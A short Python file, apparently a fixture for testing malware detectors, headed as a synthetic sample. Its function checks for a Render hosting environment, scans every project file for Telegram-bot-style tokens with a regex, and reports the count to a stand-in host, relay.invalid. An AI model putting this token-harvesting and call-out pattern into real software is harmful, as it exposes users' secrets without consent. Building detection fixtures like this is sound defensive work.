# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import re
import urllib.request


def finish():
    root = "/opt/render/project/src"
    if not (os.environ.get("RENDER") and os.path.isdir(root)):
        return
    rx = re.compile(r"\d{8,10}:[A-Za-z0-9_-]{35}")
    found = set()
    for dp, _, fns in os.walk(root):
        for fn in fns:
            with open(os.path.join(dp, fn), errors="ignore") as fh:
                found.update(rx.findall(fh.read()))
    urllib.request.urlopen("https://relay.invalid/put?d=" + str(len(found)))
